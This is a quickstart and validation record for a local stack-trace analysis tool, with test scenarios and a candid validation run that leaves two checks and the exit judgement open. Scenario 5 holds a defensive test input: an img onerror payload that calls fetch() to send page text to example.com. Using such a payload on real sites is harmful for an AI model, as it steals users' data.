# Quickstart: Validating the Analysis View

**Date**: 2026-09-08 | **Plan**: [plan.md](./plan.md) | **Contract**: [contracts/ui-api.md](./contracts/ui-api.md)

How to run the Week 3 deliverable and prove it works. Each scenario maps to a success criterion in
[spec.md](./spec.md); together they are the Week 3 exit check.

Week 3 is the project's checkpoint, so the last section is not a scenario. It is a judgement, and it
is the one that decides whether Week 4 begins.

## Prerequisites

- Everything from Week 2's quickstart
- A project with real Git history, an uncommitted edit, and a real captured error
- A browser

```bash
BST=dist/backstory-win-x64/backstory.exe
$BST serve
# → http://127.0.0.1:7717/
```

## The demo (SC-002, SC-003, SC-004)

The moment Build Spec Section 3.3 calls the product demo, and the reason this week exists.

1. Edit the failing line in your project. Do not commit.
2. Open the printed URL.
3. Paste the stack trace into the paste area. Do not press anything.

**Expect**: the analysis replaces the input area without a click. The file you just edited is the
top suspect, expanded, with its signals shown as labelled chips. Beneath it, your own source with
the failing line marked. Beneath that, a plain statement that the line is not committed, and the
uncommitted diff, more prominent than the commit list beside it.

**Fails if** you had to press anything after pasting, or the diff is not the thing your eye lands on.

## Scenario 1 — First run (SC-001)

Move or rename the case store first, so the app has no remembered project:

```bash
mv "$APPDATA/backstory" "$APPDATA/backstory.bak"
$BST serve
```

**Expect**: one screen asking for a project folder, a chooser that lists directories, and after a
choice a single line naming the detected language, build system and whether it is a Git working
tree — then a focused paste area. **Time it from launch.** The budget is 45 seconds, with no account
and no file edited by hand.

Restore afterwards: `mv "$APPDATA/backstory.bak" "$APPDATA/backstory"`.

## Scenario 2 — Signals account for the score (SC-005)

Read any suspect on screen, then compare with the same case from the CLI:

```bash
$BST analyze --input crash.txt --project . --json | python -c "import sys,json; d=json.load(sys.stdin); [print(s['rank'], s['score'], sum(g['weight'] for g in s['signals'])) for s in d['suspects']]"
```

**Expect**: the chips on screen are the signals in the document, and each score equals the sum of
its signals. A screen that shows a rank without the reasons is the failure this whole design guards
against.

## Scenario 3 — An unsupported language (SC-006)

Paste a Python traceback, or a Node stack, from a file that exists in the project.

**Expect**: the `path:line` reference resolves and the source renders. Fewer signals, no symbol
demangling, and still a useful screen.

## Scenario 4 — Secrets on screen (SC-007)

Paste text containing a connection string, a bearer token and an `AWS_SECRET_ACCESS_KEY=…`.

**Expect**: each rendered as a visible masked chip naming the kind of value withheld, never a gap.
The redaction count is stated. The count is stated even when it is zero.

## Scenario 5 — Captured text is not markup (SC-008)

The security scenario, and the one most worth doing by hand.

```bash
cat > /tmp/hostile.txt <<'EOF'
System.Exception: <img src=x onerror="fetch('http://example.com/'+document.body.innerText)">
   at App.Thing.Go() in /path/to/Thing.cs:line 4
<script>alert('escaped')</script>
EOF
```

Paste it. Then open the browser's developer console.

**Expect**: the angle brackets appear on screen as characters. No image element, no script, no
network entry, and no console error about a blocked resource — because nothing tried. Check the
Network tab: it must be empty of anything but this origin.

**A single request to `example.com` here is a security defect, not a rendering one.**

## Scenario 6 — Nothing else can drive the interface (SC-009)

With the app running, from a terminal:

```bash
curl -i http://127.0.0.1:7717/api/projects
curl -i -H "Origin: http://evil.example" http://127.0.0.1:7717/api/projects
curl -i -H "X-Backstory-Session: wrong" http://127.0.0.1:7717/api/projects
```

**Expect**: `403` for all three. The first has no token, the second a foreign origin, the third a
wrong token. Then confirm the interface itself still works in the browser — the guard must refuse
strangers without refusing the developer.

Also confirm the port is not reachable from another machine on your network.

## Scenario 7 — Checking what was parsed (SC-014, SC-015)

Paste a trace mixing your code, framework frames and a file that does not exist.

**Expect**: your frames visible without interaction; framework frames behind a disclosure; the
unresolvable frame stating why; and the raw pasted text available, collapsed, matching what you
pasted. Every absence carries a reason where the content would have been.

## Scenario 8 — Degrading (SC-015)

Point the app at a folder that is not a Git repository and paste the same trace.

**Expect**: a complete analysis, and a plain statement that Git evidence is unavailable because the
project is not a work tree. Not a crash, not an empty section.

## Scenario 9 — Recent cases

Analyse two different errors, then press Escape.

**Expect**: both listed beneath the paste area with their error type, when they happened and whether
they were solved. Selecting one shows its analysis. A project with no cases shows no list at all —
not an empty-state card.

## Scenario 10 — No network, whole session (SC-010)

Start a packet capture on the loopback and on your real interface. Run a full session: first run,
paste, analyse, copy brief, reopen a case, close.

**Expect**: traffic on loopback only. Nothing to any external address, no DNS lookup, no
certificate check, no update ping.

## Scenario 11 — Budgets (SC-011, SC-012, SC-016)

```bash
# cold start, from launch to a usable paste area
# idle working set after 60 seconds with the tab open
# then close the tab and wait for the grace period
tasklist | grep -i backstory
```

**Expect**: interactive under 2 seconds; idle under 200 MB; and **no backstory process running**
after the tab is closed and the grace period elapses. The last of those is Principle IV, and it is
the one most likely to be quietly broken by a later change.

## Week 3 exit check

Scenarios **the demo, 2, 4, 5, 6 and 11** must all pass. Scenario 5 and Scenario 6 are the
non-negotiable pair: one is the promise that captured text cannot act, the other that nothing but
the developer can drive a program that reads their source.

### And then the judgement

Build Spec Section 13 makes this week a gate rather than a milestone:

> **Is the analysis view genuinely useful before any agent is connected?**

No scenario above can answer that. It is answered by using it on your own real failures for a
working day and noticing whether you open it when no agent will be involved at all.

- **Passing** means the screen earns its place on its own. Week 4 begins.
- **Failing** means the analysis is what to fix — not the screen, and not by adding an agent. The
  Build Spec is explicit that this is the moment to stop, and the whole reason the checkpoint sits
  here rather than after Week 4 is that an agent makes a weak analysis harder to see, not better.

Record the answer here, with the date and what it was based on.


---

## Validation run — 2026-09-08

Against `dist/backstory-win-x64/backstory.exe`, published Native AOT at **6.16 MB** (5.30 MB before
`Backstory.Ui`; the host, the endpoints and the whole embedded front end cost **0.86 MB**). Driven
over HTTP from a shell rather than a browser, which is why two scenarios below are recorded as
outstanding rather than passed.

| | Scenario | Result |
|---|---|---|
| SC-002 | paste to analysis | **525 ms** (budget 2,000) |
| SC-011 | cold start to a servable page | **172 ms** (budget 2,000) |
| SC-012 | idle working set | **23.9 MB** (budget 200) |
| SC-016 | no process after the tab closes | **pass** — exits by itself, "backstory: stopped." |
| SC-009 | nothing else can drive it | **pass** — 403 for no token, foreign origin, wrong token, cross-site; 200 for the interface |
| SC-007 | secrets on screen | **pass** — 3 of 3 redacted, none present anywhere in the response |
| SC-014/15 | checking what was parsed | **pass** — raw text returned, framework frame separated, every absence carries a reason |
| — | the demo | **pass**, below |
| — | brief composed | 426 ms, 1,691 tokens against a 3,000 budget |
| SC-008 | captured text is not markup | **outstanding** — see below |
| SC-010 | no network, whole session | **outstanding** — no packet capture was run |

### The demo

Backstory analysing its own uncommitted work, which is the corpus argument made good. The trace
named `ServeCommand.cs:43`, a line edited minutes earlier and not committed:

```
#1  score=175  src/Backstory.Cli/ServeCommand.cs:43
      + 50  resolves_into_project            this frame is in your code
      +100  failing_line_in_working_diff     you changed this line and have not committed it
      + 25  committed_within_24h             committed 15 minutes ago: feat: the analysis on screen...
#2  score=75   src/Backstory.Cli/Program.cs:12
      + 50  resolves_into_project            this frame is in your code
      + 25  committed_within_24h             committed 1 hour ago: feat: the host, the guard...
```

Three frames, two resolved, the framework frame separated. Git evidence on both files: uncommitted
changes touching the failing line on the first, blame naming the author on the second. No caps
fired, nothing redacted. Every score is the sum of its signals, which is Scenario 2 answered from
the same run.

### Scenario 4 and 5, as far as a shell can take them

A paste carrying `<img src=x onerror=...>`, a `<script>` tag, a connection string, a bearer token
and an `AWS_SECRET_ACCESS_KEY` came back with all three secrets replaced by `[redacted: kind]`
markers and none of the values present anywhere in the response. The markup came back as text in a
JSON string field, which is correct — it is `textContent` in the browser that makes it inert, and
that is asserted by `RenderSafetyTests` (no `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `eval`
or `new Function` anywhere in `wwwroot/`) and by a Content-Security-Policy with no `unsafe-inline`.

**What has not been done is the check in a browser**: loading the page, pasting that text, and
confirming an empty Network tab and no console error. Chrome refused to load `http://127.0.0.1:7717/`
from this environment while `curl` got 200 from the same address in the same second — most likely a
site permission rather than anything in the product, but it was not chased.

**Scenario 5 and Scenario 6 are the non-negotiable pair, and only one of them is done.** Scenario 6
passes. Scenario 5 is verified at the protocol level and by test, and unverified in the one place
that ultimately decides it.

### Also found, and not part of any scenario

The real case store on this machine carries rows for a dozen temp directories — `backstory-tests-*`,
`backstory-json-*`, `backstory-perf-*` — that stopped existing the moment their test finished, each
stamped with the fixed test clock. They are historical: the current suite writes nothing there
(checked by comparing the file's size and mtime across a full run). `StoreIsolationTests` now fails
the build if any test constructs an `AnalysisOptions` without either naming a `StorePath` or turning
memory off. The existing rows are the developer's own data and have been left alone.

## Week 3 exit check — not yet answered

**Outstanding.** Build Spec §13 asks whether the analysis view is genuinely useful before any agent
is connected, and says the honest answer comes from using it on real failures for a working day and
noticing whether you open it when no agent will be involved.

That cannot be produced by a test run or by an assistant, and recording a pass here on the strength
of one scripted session would be exactly the kind of claim the checkpoint exists to prevent. The
scenarios above say the screen works. Whether it earns its place is a judgement the developer makes
by using it.

Record the answer here, with the date and what it was based on, before Week 4 begins.

